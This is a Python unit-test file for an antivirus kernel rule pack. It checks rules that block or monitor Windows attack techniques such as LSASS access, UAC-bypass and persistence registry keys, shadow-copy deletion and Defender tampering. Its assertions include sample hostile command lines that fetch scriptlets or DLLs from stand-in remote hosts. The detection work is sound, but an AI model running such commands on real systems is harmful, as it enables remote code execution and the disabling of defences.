"""Unit tests for main-program direct DreamAVApiGuard system-tenant integration."""
from __future__ import annotations

import os

import pytest

from dreamav.guard.api_defense import ApiDefenseManager
from dreamav.guard import apiguard_rulepack as rulepack
from dreamav.guard.kernel_api_guard import (
    KernelApiGuardService,
    builtin_rule_summaries,
    builtin_system_rules,
    kernel_event_audit,
    kernel_event_to_api_call,
)
from dreamav.ipc import protocol as p
from dreamav.r0 import api_guard_client as ag


class FakeError(Exception):
    def __init__(self, message: str = "fake error", winerror: int | None = None):
        super().__init__(message)
        self.winerror = winerror


class FakeApiGuardClient:
    """In-memory single-tenant fake for exercising KernelApiGuardService."""

    def __init__(self, *, version=None, anchor_pid: int = 0,
                 fail_open: int | None = None, fail_set_rules: int | None = None):
        self.version_info = {
            "abi_version": 1, "driver_version": "1.8.1", "max_rules": 512,
            "max_events": 128, "event_batch": 16, "callback_mask": 0x3F,
            "max_owners": 2, "events_per_owner": 64,
        }
        if version:
            self.version_info.update(version)
        self.anchor_pid = anchor_pid
        self.fail_open = fail_open
        self.fail_set_rules = fail_set_rules
        self.opened = False
        self.closed = False
        self.open_fallback = None
        self.mode = "monitor"
        self.rules: list[dict] = []
        self.rules_generation = 0
        self.events: list[dict] = []
        self.calls: list[str] = []
        self.checks = {"process_access": 0, "registry": 0, "process_create": 0}
        self.blocked_counts = {"process_access": 0, "registry": 0, "process_create": 0}

    def open(self, fallback_read_only: bool = True):
        self.calls.append("open")
        self.open_fallback = fallback_read_only
        if self.fail_open is not None:
            raise FakeError("open denied", winerror=self.fail_open)
        self.opened = True
        return self

    def close(self):
        self.calls.append("close")
        self.closed = True

    def version(self):
        self.calls.append("version")
        return dict(self.version_info)

    def status(self, owner_id=ag.OWNER_SYSTEM):
        self.calls.append("status")
        blocked = self.blocked_counts
        return {
            "abi_version": 1, "driver_version": self.version_info["driver_version"],
            "enabled": True, "mode": self.mode, "mode_code": ag.MODE_VALUES[self.mode],
            "rule_count": len(self.rules), "rule_generation": self.rules_generation,
            "process_rule_count": sum(1 for r in self.rules if r.get("type") == ag.RULE_PROCESS_ACCESS),
            "registry_rule_count": sum(1 for r in self.rules if r.get("type") == ag.RULE_REGISTRY),
            "process_create_rule_count": sum(
                1 for r in self.rules if r.get("type") == ag.RULE_PROCESS_CREATE),
            "event_count": len(self.events), "event_capacity": 64,
            "event_dropped": 0,
            "process_access_checks": self.checks["process_access"],
            "process_access_blocked": blocked["process_access"],
            "registry_checks": self.checks["registry"], "registry_blocked": blocked["registry"],
            "process_create_checks": self.checks["process_create"],
            "process_create_blocked": blocked["process_create"],
            "callback_mask": 0x3F, "callback_names": [
                "process_handle", "thread_handle", "registry", "process_create",
                "image_load", "thread_create"],
            "anchor_pid": self.anchor_pid,
            "last_error": 0, "block_owner_mask": 1 if self.mode == "block" else 0,
            "block_owner_mask_hex": "0x00000001" if self.mode == "block" else "0x00000000",
            "block_owner_names": ["system"] if self.mode == "block" else [],
            "owner_id": ag.OWNER_SYSTEM, "owner": "system", "scope": "tenant",
        }

    def set_rules(self, rules):
        self.calls.append("set_rules")
        if self.fail_set_rules is not None:
            raise FakeError("insufficient resources", winerror=self.fail_set_rules)
        self.rules = ag.normalize_rules(rules)
        for row in self.rules:
            row["owner_id"] = ag.OWNER_SYSTEM
        self.rules_generation += 1
        return self.status()

    def set_mode(self, mode):
        self.calls.append(f"set_mode:{mode}")
        from dreamav.r0.api_guard_client import MODE_VALUES

        if mode not in MODE_VALUES:
            raise ValueError("mode must be monitor or block")
        self.mode = mode
        return self.status()

    def clear_rules(self):
        self.calls.append("clear_rules")
        self.rules = []
        self.rules_generation += 1
        return self.status()

    def clear_events(self):
        self.calls.append("clear_events")
        self.events.clear()
        return self.status()

    def set_anchor(self, process_id=0):
        self.calls.append(f"set_anchor:{process_id}")
        self.anchor_pid = int(process_id)
        return self.status()

    def get_events(self, limit=16):
        self.calls.append(f"get_events:{limit}")
        rows = self.events[:max(0, int(limit))]
        del self.events[:len(rows)]
        for row in rows:
            etype = str(row.get("type") or "")
            if etype in self.checks:
                self.checks[etype] += 1
                if row.get("blocked"):
                    self.blocked_counts[etype] += 1
        return {"events": rows, "count": len(rows), "dropped": 0}


def _kernel_registry_event(**overrides):
    row = {
        "unix_ms": 1700000000000, "time": "2023-11-14T22:13:20Z",
        "type": "registry", "type_code": ag.RULE_REGISTRY,
        "action": "block", "action_code": ag.ACTION_BLOCK,
        "operation": ag.REG_OP_SET_VALUE, "operation_names": ["set_value"],
        "rule_index": 9, "owner_id": 0, "owner": "system",
        "caller_pid": 4321, "target_pid": 0,
        "original_access": 0, "applied_access": 0,
        "result_status": ag.STATUS_ACCESS_DENIED, "blocked": True,
        "flags": 0, "flag_names": [],
        "caller": r"C:\Users\Public\dropper.exe",
        "target": r"HKCU\Software\Classes\ms-settings\Shell\Open\command",
        "extra": "", "caller_native": "", "target_native": "",
    }
    row.update(overrides)
    return row


def _kernel_process_event(**overrides):
    row = {
        "unix_ms": 1700000000000, "time": "2023-11-14T22:13:20Z",
        "type": "process_access", "type_code": ag.RULE_PROCESS_ACCESS,
        "action": "block", "action_code": ag.ACTION_BLOCK,
        "operation": ag.PROC_OP_CREATE, "operation_names": ["create"],
        "rule_index": 0, "owner_id": 0, "owner": "system",
        "caller_pid": 4321, "target_pid": 500,
        "original_access": 0x1010, "applied_access": 0,
        "result_status": ag.STATUS_ACCESS_DENIED, "blocked": True,
        "flags": 0, "flag_names": [],
        "caller": r"C:\Windows\System32\cmd.exe",
        "target": r"C:\Windows\System32\lsass.exe",
        "extra": "", "caller_native": "", "target_native": "",
    }
    row.update(overrides)
    return row


def test_builtin_rules_are_bounded_low_noise_and_normalizable():
    from collections import Counter

    rules = builtin_system_rules()
    assert len(rules) == len(builtin_rule_summaries()) == 335
    assert sum(1 for r in rules if r["action"] == "block") == 249
    counts = Counter((r["type"], r["action"]) for r in rules)
    assert counts[("process_access", "block")] == 56
    assert counts[("registry", "block")] == 33
    assert counts[("process_create", "block")] == 160
    assert counts[("process_access", "monitor")] == 1
    assert counts[("registry", "monitor")] == 30
    assert counts[("process_create", "monitor")] == 26
    assert counts[("kernel_image", "monitor")] == 8
    assert counts[("thread_create", "monitor")] == 21
    assert counts[("kernel_image", "block")] == 0
    assert counts[("thread_create", "block")] == 0
    # PROCESS_TERMINATE(0x1) must be in the rule strip mask; otherwise the
    # driver sees zero intersection for terminate-only opens and both block
    # and monitor rules silently miss them.
    assert rulepack.PROCESS_STRIP_MASK & 0x1
    assert rulepack.PROCESS_STRIP_MASK == 0x7B
    assert rules[0]["access_mask"] & 0x1
    assert next(r for r in rules if r["target"] == "lsaiso.exe")["access_mask"] == rulepack.PROCESS_STRIP_MASK
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 335
    signatures = {
        (r["type"], r["action"], r["caller"], r["target"], r["value"],
         r.get("operations"), r.get("access_mask"))
        for r in normalized
    }
    assert len(signatures) == 335
    # block rules stay ahead of monitor rules within each type so narrow blocks
    # are never shadowed by broader monitor rules of the same type.
    for rule_type in ("process_access", "registry", "process_create"):
        indices = [i for i, r in enumerate(rules) if r["type"] == rule_type]
        block_indices = [i for i in indices if rules[i]["action"] == "block"]
        monitor_indices = [i for i in indices if rules[i]["action"] == "monitor"]
        assert block_indices and monitor_indices
        assert max(block_indices) < min(monitor_indices)
    # Each block rule is a high-confidence single-action target.
    blocked_targets = {str(r["target"]).lower() for r in rules if r["action"] == "block"}
    assert "lsass.exe" in blocked_targets
    assert "lsaiso.exe" in blocked_targets
    assert {"winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"} <= blocked_targets
    assert {"msmpeng.exe", "mpdefendercoreservice.exe",
            "securityhealthservice.exe", "mssense.exe"} <= blocked_targets
    for target in ("winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"):
        assert next(r for r in rules if r["action"] == "block" and r["target"] == target)["access_mask"] == rulepack.PROCESS_STRIP_MASK
    assert not any(r["type"] == "process_access" and r["action"] == "monitor"
                   and r["target"] in {"winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"}
                   for r in rules)
    assert rulepack.INJECTION_STRIP_MASK == 0x7A
    assert rulepack.INJECTION_TARGET_MASK == 0x6A
    assert rulepack.INJECTION_WRITE_MASK == 0x2A
    assert rulepack.INJECTION_WRITE_MASK & 0x40 == 0
    pa_blocks = [r for r in rules if r["type"] == "process_access" and r["action"] == "block"]
    pa_block_rows = {(r["caller"].lower(), r["target"].lower(), r["access_mask"]) for r in pa_blocks}
    for caller in ("p*w*sh*.exe", "*script.exe",
                   "mshta.exe", "rundll32.exe", "regsvr32.exe",
                   "winword.exe", "excel.exe", "outlook.exe",
                   "powerpnt.exe", "msaccess.exe", "onenote.exe", "mspub.exe"):
        assert (caller, "*", rulepack.INJECTION_STRIP_MASK) in pa_block_rows
    assert not any(c in ("powershell.exe", "pwsh.exe", "powershell_ise.exe")
                   for c, _, _ in pa_block_rows)
    for caller in ("msedge*.exe", "chrome.exe", "python*.exe", "node.exe",
                   "w3wp.exe", "installutil.exe", "msbuild.exe",
                   "regasm.exe", "regsvcs.exe", "msiexec.exe", "explorer.exe"):
        assert (caller, "*", rulepack.INJECTION_WRITE_MASK) in pa_block_rows
        assert (caller, "*", rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
    # Fused basename patterns replace separate per-binary rules.
    for old in ("wscript.exe", "cscript.exe", "msedge.exe"):
        assert old not in {c for c, _, _ in pa_block_rows}
    assert "python.exe" not in {c for c, _, _ in pa_block_rows}
    assert "pythonw.exe" not in {c for c, _, _ in pa_block_rows}
    for caller in (r"*\Users\Public\*", r"*\Downloads\*"):
        assert (caller.lower(), "*", rulepack.INJECTION_STRIP_MASK) in pa_block_rows
    # Fused: a single *\Temp\* path caller rule covers Windows\Temp and
    # AppData\Local\Temp and any other Temp staging directory.
    assert (r"*\temp\*", "*", rulepack.INJECTION_WRITE_MASK) in pa_block_rows
    assert not any(c.lower() in (r"*\windows\temp\*", r"*\appdata\local\temp\*")
                   for c, _, _ in pa_block_rows)
    injection_targets = (
        "dwm.exe", "Sense*.exe", "SgrmBroker.exe",
        "Spp*.exe", "taskhostw.exe", "runtimebroker.exe",
        "sihost.exe", "svchost.exe", "Search*.exe", "wmiprvse.exe", "spoolsv.exe",
        "MpCmdRun.exe", "NisSrv.exe",
        "LogonUI.exe", "userinit.exe", "Consent.exe", "smartscreen.exe",
        "LockApp.exe",
    )
    for target in injection_targets:
        assert ("*", target.lower(), rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    for fused in ("Sense*.exe", "Spp*.exe", "Search*.exe"):
        assert ("*", fused.lower(), rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    for removed in ("senseir.exe", "sensecncproxy.exe", "sppsvc.exe",
                    "sppextcomobj.exe", "searchindexer.exe", "searchprotocolhost.exe"):
        assert ("*", removed, rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
    assert {r["target"].lower() for r in rules
            if r["type"] == "process_access" and r["action"] == "monitor"} == {
        "explorer.exe",
    }
    assert ("*", "svchost.exe", rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    # Narrow blocks stay ahead of broad monitors in rule order.  Driver 1.7.1
    # also skips rules whose access mask does not intersect DesiredAccess, so a
    # zero-intersection rule can no longer shadow a later rule in the tenant.
    first_caller = next(i for i, r in enumerate(pa_blocks) if r["caller"] != "*")
    last_caller = max(i for i, r in enumerate(pa_blocks) if r["caller"] != "*")
    first_injection_target = min(
        i for i, r in enumerate(pa_blocks)
        if r["caller"] == "*" and r["access_mask"] == rulepack.INJECTION_TARGET_MASK
    )
    assert all(r["access_mask"] == rulepack.PROCESS_STRIP_MASK
               for r in pa_blocks[:first_caller])
    full_caller_count = (len(rulepack._INJECTION_CALLERS_FULL)
                         + len(rulepack._INJECTION_CALLER_PATHS_FULL))
    assert all(r["access_mask"] == rulepack.INJECTION_STRIP_MASK
               for r in pa_blocks[first_caller:first_caller + full_caller_count])
    assert all(r["access_mask"] == rulepack.INJECTION_STRIP_MASK
               for r in pa_blocks[first_caller:last_caller + 1]
               if r["caller"] in rulepack._INJECTION_CALLERS_FULL)
    assert last_caller < first_injection_target
    assert any("image file execution options" in t.lower() for t in blocked_targets)
    assert any(t.endswith(r"\ms-settings\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\mscfile\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\exefile\shell\*\command") for t in blocked_targets)
    assert not any(t.endswith(r"\exefile\shell\runas\command") for t in blocked_targets)
    assert not any(t.endswith(r"\exefile\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\ms-msdt\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\search-ms\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\folder\shell\open\command") for t in blocked_targets)
    assert any("silentprocessexit" in t.lower() for t in blocked_targets)
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "schtasks.exe") == 6
    assert not any(r["type"] == "process_create" and r["action"] == "block"
                   and r["target"] == "schtasks.exe" and r["value"] == "* -enc*"
                   for r in rules)
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "sc.exe") == 24
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "wbadmin.exe") == 2
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "bcdedit.exe") == 4
    assert "vssadmin.exe" in blocked_targets
    # Registry value rules must target the value's owning key (no stray trailing \*),
    # otherwise driver wildcard matching never sees Run/Winlogon/Lsa writes.
    targets = {str(r["target"]) for r in rules}
    assert r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa*" in targets
    assert r"HKLM\SOFTWARE\*Microsoft\Windows Defender*" in targets
    assert r"HKLM\SOFTWARE\*Microsoft\Windows\CurrentVersion\*Run*" in targets
    assert r"HKU\*\Software\Microsoft\Windows\CurrentVersion\*Run*" in targets
    assert r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon*" in targets
    assert r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager*" in targets
    assert r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache*" in targets
    assert r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors*" in targets
    assert r"HKLM\SOFTWARE\*Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects*" in targets
    assert r"HKLM\SYSTEM\CurrentControlSet\Services\*" in targets
    assert r"\Registry\*\*Classes\*CLSID\*\*Server32" in targets
    assert r"\Registry\Machine\*\*Firewall*" in targets
    # Round 14 fusions/drops: old split COM Server32 and firewall monitors,
    # plus low-value CurVer / ExtensionInstallForcelist monitors, are gone.
    for retired_target in (
        r"HKU\*\Software\Classes\CLSID\*\*Server32",
        r"HKLM\SOFTWARE\Classes\*CLSID\*\*Server32",
        r"HKU\*\Software\Classes\ms*\CurVer",
        r"HKLM\SOFTWARE\Policies\*\ExtensionInstallForcelist*",
        r"HKLM\SOFTWARE\Policies\Microsoft\WindowsFirewall*",
        r"HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy*",
    ):
        assert retired_target not in targets
    assert r"HKLM\SAM*" in targets and r"\Registry\*" in targets
    assert r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCertDlls" in targets
    appcert = next(r for r in rules if r["type"] == "registry"
                   and r["target"].lower().endswith(r"\session manager\appcertdlls"))
    assert appcert["action"] == "block"
    # Winlogon Userinit value write is blocked; whole Winlogon key remains monitored.
    userinit_block = next(r for r in rules if r["type"] == "registry"
                          and r["action"] == "block"
                          and r["target"].endswith(r"\CurrentVersion\Winlogon"))
    assert userinit_block["value"] == "Userinit"
    assert userinit_block["operations"] == ["set_value"]
    assert any(r["type"] == "registry" and r["action"] == "monitor"
               and r["target"].endswith(r"\CurrentVersion\Winlogon*") for r in rules)
    # Round 16: trailing * on the Winlogon monitor also covers subkeys (Notify).
    import fnmatch
    winlogon_monitor = next(r for r in rules if r["type"] == "registry"
                            and r["action"] == "monitor"
                            and r["target"].endswith(r"\CurrentVersion\Winlogon*"))
    assert fnmatch.fnmatchcase(
        r"\registry\machine\software\microsoft\windows nt\currentversion\winlogon\notify",
        ag.registry_pattern_to_native(winlogon_monitor["target"]).lower())
    # AppInit_DLLs/LoadAppInit_DLLs value write is blocked; COM per-user TreatAs
    # is blocked (no longer monitor-only).
    appinit_block = next(r for r in rules if r["type"] == "registry"
                         and r["action"] == "block"
                         and r["value"] == "*AppInit_DLLs*")
    assert appinit_block["operations"] == ["set_value"]
    assert appinit_block["target"] == r"HKLM\SOFTWARE\*Microsoft\Windows NT\CurrentVersion\Windows"
    assert r"HKU\*\Software\Classes\CLSID\*\TreatAs" in targets
    treatas = next(r for r in rules if r["type"] == "registry"
                   and r["target"] == r"HKU\*\Software\Classes\CLSID\*\TreatAs")
    assert treatas["action"] == "block"
    # No built-in rule may use HKCU: the client expands HKCU only to the
    # uploading process SID, missing other users and SYSTEM service contexts.
    assert not any(str(r.get("target", "")).upper().startswith("HKCU\\") for r in rules)
    normalized_targets = {r["target"] for r in normalized if r["type"] == ag.RULE_REGISTRY}
    assert r"\Registry\User\*\Software\Microsoft\Windows\CurrentVersion\*Run*" in normalized_targets
    # HKU\* expands to a wildcard over every loaded user hive, so a built-in
    # rule also matches a different logged-in user's SID (not just the uploader).
    import fnmatch
    assert fnmatch.fnmatchcase(
        r"\registry\user\s-1-5-21-9999-1001\software\microsoft\windows\currentversion\run",
        r"\registry\user\*\software\microsoft\windows\currentversion\*run*",
    )
    assert fnmatch.fnmatchcase(
        r"\registry\user\s-1-5-21-9999-1001\software\microsoft\windows\currentversion\policies\explorer\run",
        r"\registry\user\*\software\microsoft\windows\currentversion\*run*",
    )
    # High-confidence parent/script-host chains stay ahead of monitor rules.
    process_create_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                             for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    assert ("lsass.exe", "*", "*") in process_create_blocks
    for caller in ("winword.exe", "excel.exe", "outlook.exe", "msedge*.exe", "chrome.exe"):
        assert (caller, "p*w*sh*.exe", "* -enc*") in process_create_blocks
    assert ("msedge.exe", "p*w*sh*.exe", "* -enc*") not in process_create_blocks
    # PowerShell Desktop + PowerShell 7 fused onto one target basename wildcard.
    assert ("*", "p*w*sh*.exe", "*win32_shadowcopy*delete*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*$true*") in process_create_blocks
    assert not any(t in ("powershell.exe", "pwsh.exe") for _, t, _ in process_create_blocks)
    for bcd in ("*deletevalue*recoveryenabled*", "*deletevalue*bootstatuspolicy*"):
        assert ("*", "bcdedit.exe", bcd) in process_create_blocks
    for caller in ("winlogon.exe", "spoolsv.exe"):
        assert (caller, "mshta.exe", "*") in process_create_blocks
        assert (caller, "rundll32.exe", "*") in process_create_blocks
        assert (caller, "*script.exe", "*") in process_create_blocks
        assert (caller, "wscript.exe", "*") not in process_create_blocks
    for target in ("cmd.exe", "p*w*sh*.exe", "*script.exe", "mshta.exe", "rundll32.exe"):
        assert ("services.exe", target, "*") in process_create_blocks
    assert ("services.exe", "wscript.exe", "*") not in process_create_blocks
    for target in ("cmd.exe", "p*w*sh*.exe", "*script.exe", "mshta.exe",
                   "regsvr32.exe", "rundll32.exe"):
        assert ("svchost.exe", target, "*") in process_create_blocks
    assert ("svchost.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("*script.exe", "p*w*sh*.exe", "* -enc*") in process_create_blocks
    assert ("mshta.exe", "p*w*sh*.exe", "* -enc*") in process_create_blocks
    assert ("winlogon.exe", "p*w*sh*.exe", "*") in process_create_blocks
    assert ("spoolsv.exe", "p*w*sh*.exe", "*") in process_create_blocks
    assert not any(c in ("wscript.exe", "cscript.exe") for c, _, _ in process_create_blocks)
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*") not in process_create_blocks
    # Defender tamper actions upgraded from monitor to block.
    assert ("*", "sc.exe", "*stop*wscsvc*") in process_create_blocks
    assert ("*", "sc.exe", "*stop*securityhealthservice*") in process_create_blocks
    assert ("*", "sc.exe", "*delete*securityhealthservice*") in process_create_blocks
    assert ("*", "sc.exe", "*config*wscsvc*start*=*disabled*") in process_create_blocks
    assert ("*", "sc.exe", "*config*securityhealthservice*start*=*disabled*") in process_create_blocks
    assert ("*", "taskkill.exe", "*mssense.exe*") in process_create_blocks
    assert ("*", "net*.exe", "*stop*w*defend*") in process_create_blocks
    assert ("*", "net*.exe", "*stop*windefend*") not in process_create_blocks
    # Round 16: net stop also accepts the service display name.
    # Taskkill blocks for MsMpEng / SecurityHealthService were retired because
    # process_access 0x7B already blocks terminate handles from every caller.
    assert ("*", "taskkill.exe", "*msmpeng.exe*") not in process_create_blocks
    assert ("*", "taskkill.exe", "*securityhealthservice.exe*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*w*defend*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*windefend*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*w*defend*disabled*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*disabled*w*defend*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*w*defend*stop*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*windefend*disabled*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*windefend*") not in process_create_blocks
    # Round 14: service/COM-host chains missing from earlier child blocks.
    assert ("winlogon.exe", "regsvr32.exe", "*") in process_create_blocks
    assert ("services.exe", "regsvr32.exe", "*") in process_create_blocks
    assert ("*", "wmic.exe", "*process*call*create*p*w*sh* -enc*") in process_create_blocks
    assert ("*", "certutil.exe", "*urlcache*://*") in process_create_blocks
    assert ("*", "reg.exe", r"*delete*microsoft\windows defender*") in process_create_blocks
    for suffix in (r"\users\public\*", r"\windows\temp\*", r"\downloads\*", r"\appdata\*"):
        assert ("*", "sc.exe", "*binpath*" + suffix) in process_create_blocks
    # Office macros spawning mshta / script hosts are blocked for Word/Excel/Outlook.
    for caller, target in (
        ("winword.exe", "mshta.exe"), ("winword.exe", "*script.exe"),
        ("excel.exe", "mshta.exe"), ("excel.exe", "*script.exe"),
        ("outlook.exe", "mshta.exe"),
    ):
        assert (caller, target, "*") in process_create_blocks
    assert ("winword.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("excel.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("*", "mshta.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\downloads\*") in process_create_blocks
    assert ("*", "*script.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "*script.exe", r"*\downloads\*") in process_create_blocks
    assert not any(t in ("cscript.exe", "wscript.exe") for _, t, _ in process_create_blocks)
    # Fused process_create value rules: http(s) and javascript:/vbscript: each
    # collapse to one wildcard; downloads staging is blocked for these hosts.
    assert ("*", "mshta.exe", "*://*") in process_create_blocks
    assert ("*", "mshta.exe", r"*\\*") in process_create_blocks
    assert ("*", "mshta.exe", "*http*//*") not in process_create_blocks
    assert ("*", "mshta.exe", "*script:*") in process_create_blocks
    assert ("*", "regsvr32.exe", "*?i:*://*") in process_create_blocks
    assert ("*", "regsvr32.exe", r"*\\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\\*") in process_create_blocks
    assert ("*", "regsvr32.exe", r"*\users\public\*") in process_create_blocks
    assert fnmatch.fnmatchcase('regsvr32 /i:"https://x/a.sct" scrobj.dll',
                               "*?i:*://*")
    assert fnmatch.fnmatchcase(r"regsvr32 -i:ftp://x/a.sct scrobj.dll",
                               "*?i:*://*")
    assert fnmatch.fnmatchcase(r"regsvr32 /i:C:\Windows\a.scr scrobj.dll",
                               "*?i:*://*") is False
    assert fnmatch.fnmatchcase(r"mshta \\evil\share\a.hta", r"*\\*")
    assert not fnmatch.fnmatchcase(r"mshta C:\Users\a\a.hta", r"*\\*")
    assert fnmatch.fnmatchcase(r"regsvr32 \\evil\share\a.dll", r"*\\*")
    assert not fnmatch.fnmatchcase(r"regsvr32 C:\Users\a\a.dll", r"*\\*")
    assert fnmatch.fnmatchcase(r"rundll32 \\evil\share\a.dll,Entry", r"*\\*")
    assert not fnmatch.fnmatchcase(r"rundll32 C:\Users\a\a.dll,Entry", r"*\\*")
    for target in ("mshta.exe", "*script.exe", "regsvr32.exe", "schtasks.exe", "rundll32.exe"):
        assert ("*", target.lower(), r"*\downloads\*") in process_create_blocks
    assert ("*", "schtasks.exe", r"*\windows\temp\*") in process_create_blocks
    # Rundll32 from Windows\Temp is neither blocked nor monitored (installer
    # noise); Downloads is blocked above.
    assert not any(r["type"] == "process_create"
                   and r["action"] == "block"
                   and r["target"] == "rundll32.exe" and r["value"] == r"*\windows\temp\*"
                   for r in rules)
    pc_monitors = {(r["target"].lower(), r["value"].lower(), r["caller"].lower())
                   for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    assert not any(t == "rundll32.exe" and v == r"*\windows\temp\*" for t, v, _ in pc_monitors)
    assert ("p*w*sh*.exe", "*set-mppreference*-disable*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\downloads\*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\users\public\*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\windows\temp\*", "*") in pc_monitors
    assert not any(t == "powershell.exe" and v == "*downloadstring*" for t, v, _ in pc_monitors)
    assert not any(t in ("powershell.exe", "pwsh.exe") for t, _, _ in pc_monitors)
    assert ("*", "auditpol.exe", "*/clear*") in process_create_blocks
    assert ("*", "vssadmin.exe", "*delete*shadows *") in process_create_blocks
    assert not any(t == "vssadmin.exe" and v == "*delete*shadows*"
                   for _, t, v in ((r["caller"], r["target"], r["value"]) for r in rules
                                   if r["type"] == "process_create" and r["action"] == "block"))
    assert ("fsutil.exe", "*usn*deletejournal*", "*") in pc_monitors
    assert ("wevtutil.exe", "* cl*", "*") in pc_monitors
    assert ("disk*.exe", "*", "*") in pc_monitors
    assert not any(t in ("diskshadow.exe", "diskpart.exe") for t, _, _ in pc_monitors)
    assert ("p*w*sh*.exe", "*iex*", "*") in pc_monitors
    assert ("p*w*sh*.exe", "*netfirewallprofile*enabled*false*", "*") in pc_monitors
    assert not any("net.firewallprofile" in v for _, v, _ in pc_monitors)
    assert ("*.exe", "*", "w3wp.exe") in pc_monitors
    assert not any(c == "w3wp.exe" and t != "*.exe" for t, _, c in pc_monitors)
    assert ("p*w*sh*.exe", "*mppreference*exclusion*", "*") in pc_monitors
    assert not any("add-mppreference" in v for _, v, _ in pc_monitors)
    assert ("net*.exe", "* /add*", "*") in pc_monitors
    assert not any(v in ("*user* /add*", "*localgroup*administrators* /add*")
                   for _, v, _ in pc_monitors)
    # Round 17: non-urlcache URL-capable certutil usage is monitor-only
    # (the HTTP URL-cache form is blocked above), so operators still see it.
    assert ("certutil.exe", "*://*", "*") in pc_monitors
    assert not any(t == "taskkill.exe" and "sense" in v for t, v, _ in pc_monitors)
    assert not any(t == "sc.exe" and ("wscsvc" in v or "securityhealthservice" in v)
                   for t, v, _ in pc_monitors)
    assert not any(t == "certutil.exe" and "decodehex" in v for t, v, _ in pc_monitors)
    # Trimmed low-value registry monitors stay out of the shipped rule pack.
    reg_monitor_keys = {(r["target"].lower(), str(r.get("value", "")).lower())
                        for r in rules if r["type"] == "registry" and r["action"] == "monitor"}
    for dropped in (
        r"hklm\software\microsoft\windows\currentversion\policies\explorer\run*",
        r"hku\*\software\microsoft\windows nt\currentversion\windows",
        r"hklm\system\currentcontrolset\services\*\parameters",
        r"hku\*\software\microsoft\windows\currentversion\policies\system",
        r"hklm\software\policies\microsoft\windows\applocker",
        r"hklm\software\microsoft\windows defender security center*",
        r"hku\*\software\classes\clsid\*\treatas",
        r"hku\*\software\google\chrome\nativemessaginghosts*",
        r"hklm\software\microsoft\edge\nativemessaginghosts*",
    ):
        assert (dropped, "") not in reg_monitor_keys
    # 8th round: low-value monitors removed / merged into stronger rules.
    for dropped_round8 in (
        r"hklm\software\microsoft\windows nt\currentversion\appcompatflags\layers*",
        r"hklm\software\google\chrome\nativemessaginghosts*",
        r"hklm\software\microsoft\wbem\ess*",
        r"hklm\software\microsoft\wbem\cimom",
    ):
        assert (dropped_round8, "") not in reg_monitor_keys
    # 9th round: retired / merged monitors removed from the shipped rule pack.
    for dropped_round9 in (
        r"hklm\software\microsoft\windows security health*",
        r"hku\*\software\classes\ms-officecmd\shell\open\command",
    ):
        assert (dropped_round9, "") not in reg_monitor_keys
    # Round 14: low-value registry monitors retired to fund service tamper
    # blocks and higher-signal process monitors.
    for dropped_round14 in (
        r"hklm\software\policies\*\extensioninstallforcelist*",
        r"hku\*\software\classes\ms*\curver",
    ):
        assert (dropped_round14, "") not in reg_monitor_keys
    # Round 15: legacy UserInitMprLogonScript monitor retired to fund the
    # regsvr32 Users\Public block.
    assert not any("userinitmprlogonscript" in v for _, v in reg_monitor_keys)
    # 10th round: Windows key / Active Setup / Session Manager Environment
    # specific monitors folded or removed; value-specific IFEO monitors folded
    # into one whole-IFEO monitor.
    for dropped_round10 in (
        r"hklm\software\*microsoft\windows nt\currentversion\windows",
        r"hklm\software\microsoft\active setup\installed components*",
    ):
        assert (dropped_round10, "") not in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\control\session manager", "") not in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\control\session manager\environment", "") not in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\control\session manager*", "") in reg_monitor_keys
